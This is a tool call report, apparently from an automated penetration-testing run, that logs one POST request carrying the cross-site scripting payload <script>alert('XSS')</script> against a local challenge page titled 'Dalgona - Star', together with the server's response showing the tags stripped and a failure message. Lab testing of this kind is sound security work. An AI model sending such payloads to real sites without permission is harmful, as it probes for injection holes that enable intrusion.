# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: try_html_reflection_script_tag
- **Call ID**: 3KXlqwomqXZ18zTT660E3wzVeLs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: solution=<script>alert('XSS')</script>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32794/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32794/page)
[info] request packet (300 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

solution=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
[info] remote 127.0.0.1:32794 is open
[info] dns: 159ns, connect: 205.162µs, server: 2.198194903s, total: 2.199215177s
[info] response: HTTP/1.0 200 OK (body size: 1033)
[info] response packet [size:1189] saved to /home/djx/yakit-projects/temp/http-response-4164274752.txt
[info] response packet (1189 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 07 Dec 2026 09:46:29 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss24.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=solution placeholder="Enter solution...">
                    alert('XSS')
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
